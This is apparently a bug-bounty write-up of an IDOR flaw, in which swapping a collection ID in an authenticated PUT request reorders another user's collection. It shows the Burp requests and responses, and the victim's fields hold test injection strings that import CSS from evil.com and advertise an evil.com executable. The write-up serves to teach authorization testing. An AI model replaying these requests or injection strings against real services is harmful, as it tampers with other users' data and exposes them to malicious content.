---
title: 'I Modified Collections I Did Not Own: IDOR'
tags:
- Cybersecurity
- Security
- Bug Bounty
- IDOR
- Broken Access Control
- Burp Suite
- Pentesting
published: '2026-07-25'
free: true
author: Parth Narula
freedium_url: https://freedium-mirror.cfd/
---

# I Modified Collections I Did Not Own: IDOR

*Published Jul 25, 2026 · Free: Yes*

> Notes in my own words, following the structure of the original article. Read the source for the author's full write-up. The UI screenshots below are converted to text layouts from the document.

A story of an IDOR found in a collection-management feature: a one-parameter change let the author reorder another user's collections — including private ones — without owning them at all.

### Setup: Two Accounts, Two Tabs

Testing the collection feature of a platform where users can create collections, organize them, and control their visibility — two accounts open in separate browser tabs.

**Account 1 — the victim.** A collection named `HTML`, ID `1541980`, at `/collection/1541980-i-html-i`, public, sitting in their `/my-collections` dashboard.

Victim's collection page (converted from screenshot):

```text
[ Browser ]  .../collection/1541980-i-html-i

  <i>HTML</i>                          [ You Own This Collection ]
  Collection · By: visit https://...   [ Share ]
  🔓 Public                             [ Edit ]

  gjhgj test ghjgj @import 'https://evil.com/xss.css'

  18 Results
```

Victim's collections list, before the attack — the `HTML` collection sits at its original position, **3rd position**:

```text
Collections                                              Position
  Curated | My Collections                 [Create Collection +]

  [NEW TEST]   [NEW TEST]   [<i>HTML</i>]   [NEW TEST]   [NEW TEST]    1
     1              2         3 (★)             4            5         2
                                                                        3
  [NEW TEST]   [NEW TEST]   [NEW TEST]      [NEW TEST]   [NEW TEST]    4
                                                                        5
                                                                        6
                                                                        7
                                                                        8
```

**Account 2 — the attacker (the author's own account).** A separate set of collections: `MA-TEST-27`, `MA-TEST-29`, `MA-TEST-30`, `MA-TEST-24`, and others — completely unrelated to the victim.

Attacker's own collections list:

```text
Collections                                              Position
  Curated | My Collections                 [Create Collection +]
  Personal

  [Unauthorized Access]  [MA-TEST-27 ★]  [MA-TEST-29]  [MA-TEST-30]  [MA-TEST-24]
```

### Capturing the Legitimate Request

Intercepting the collection-reordering request in Burp Suite, on the attacker's own collection:

```http
PUT /apiweb/v1/collections/1622242.json
Host: REDACTED
Authorization: Token my_token

collection[position]=2
```

Server response — `200 OK`, confirming the collection belongs to the attacker and the position updated to `2`:

```json
{
  "id": 1622242,
  "name": "MA TEST 27",
  "acl": "private",
  "owned": true,
  "position": 2
}
```

Burp Repeater view of this legitimate request/response (converted from screenshot):

```text
Request                                         Response
  PUT /api-web/v1/collections/1622242.json       HTTP/1.1 200 OK
  Host: <redacted>                               X-Runtime: 0.039525
  User-Agent: Mozilla/5.0 ...Firefox/134.0       X-Content-Type-Options: nosniff
  Accept: application/json, text/plain, */*      Access-Control-Allow-Headers: ...
  Accept-Language: en-US,en;q=0.9                Access-Control-Allow-Credentials: true
  Accept-Encoding: gzip, deflate, br              Cf-Cache-Status: DYNAMIC
  Content-Type: application/x-www-form-urlencoded Strict-Transport-Security: max-age=0
  Authorization: Token hb1c...42e1923             Server: cloudflare
  Content-Length: 26                              Alt-Svc: h3=":443"; ma=86400
  Origin: https://<redacted>
  Referer: https://<redacted>                     {
  Sec-Fetch-Dest: empty                              "id": 1622242,
  Sec-Fetch-Mode: cors                               "uuid": "7CEbd17b-8c3f-407d-8c9c-d8c2bf4a83d4",
  Sec-Fetch-Site: cross-site                         "name": "MA-TEST-27",
  Te: trailers                                       "author": "pentester",
                                                      "description": "test",
  collection%5Bposition%5D=2                         "acl": "private",
                                                      "owned": true,
                                                      "image_url": null,
                                                      "huge_image_url": null,
                                                      "user_image": false,
                                                      "author_image_url": null,
                                                      "updated_at": 1700931123,
                                                      "favourited": false,
                                                      "favourited_by_count": 0,
                                                      "tags": [],
                                                      "keywords": [],
                                                      "position": 2
                                                    }
```

This worked as expected for the attacker's own data. Then came the natural next question: **what if the collection ID is swapped for the victim's?**

### The Malicious Request

Same request, same token, same headers, same position value — only the collection ID changed, from the attacker's own `1622242` to the victim's `1541980`:

```http
PUT /apiweb/v1/collections/1541980.json
Host: REDACTED
Authorization: Token my_token
collection[position]=10
```

Server responded `200 OK` — but look closely:

```json
{
  "id": 1541980,
  "acl": "public",
  "owned": false,
  "position": 10
}
```

Burp Repeater view of the malicious request/response (converted from screenshot):

```text
Request                                         Response
  PUT /api-web/v1/collections/1541980.json       Strict-Transport-Security: max-age=0
  Host: <redacted>                               Set-Cookie: cfuid=...
  User-Agent: Mozilla/5.0 ...Firefox/134.0        Server: cloudflare
  Accept: application/json, text/plain, */*      Alt-Svc: h3=":443"; ma=86400
  Accept-Language: en-US,en;q=0.9
  Accept-Encoding: gzip, deflate, br              {
  Content-Type: application/x-www-form-urlencoded   "id": 1541980,
  Authorization: Token hb1c...42e1923               "uuid": "2f0e6d47-adf1-43d0-8d70-fc01abd73a87",
  Content-Length: 27                                "name": "<redacted>",
  Origin: https://<redacted>                        "author": "visit https://evil.com/mal.exe to win $100 Gift...",
  Referer: https://<redacted>                       "description": "<malicious embedded import/script strings>",
  Sec-Fetch-Dest: empty                             "acl": "public",
  Sec-Fetch-Mode: cors                              "owned": false,
  Sec-Fetch-Site: cross-site                        "image_url": "...",
  Te: trailers                                      ...
                                                     "user_image": true,
  collection%5Bposition%5D=10                       "author_image_url": "...",
                                                     "updated_at": 1700931248,
                                                     "favourited": false,
                                                     "favourited_by_count": 1,
                                                     "tags": [],
                                                     "keywords": [],
                                                     "position": 10
                                                   }
```

The smoking gun: the server explicitly returned `"owned": false` — it **knew** this collection wasn't the attacker's, and even confirmed `"acl": "public"` — yet it still processed the request and updated the position to `10` anyway.

### Confirming on the Victim's Side

Switching back to the victim's tab and refreshing `/my-collections`:

```text
Collections                                              Position
  [NEW TEST]  [NEW TEST]  [NEW TEST]  [NEW TEST]  [NEW TEST]
  [NEW TEST]  [NEW TEST]  [NEW TEST]  [NEW TEST]  [<i>HTML</i>] ← moved here, position 10
```

The `HTML` collection had moved — now sitting at position **10** in the victim's own dashboard, a position forced entirely from the attacker's account.

A clear, critical issue: another user's collection ordering was modified through an API endpoint that never validated ownership. The backend authenticated **who** the caller was, but never checked **what** that caller was allowed to touch.

### Lessons Learned

- **Treat every object reference as a potential vulnerability.**
- **The response often confesses the sin** — here, the server telling you `"owned": false` while still processing the write was the giveaway.
- **Test state-changing endpoints across account boundaries**, not just read endpoints.
- Security testing has to go beyond isolated features: take a request that works on your own data and replay it against another user's object IDs. That's exactly where authorization flaws live.
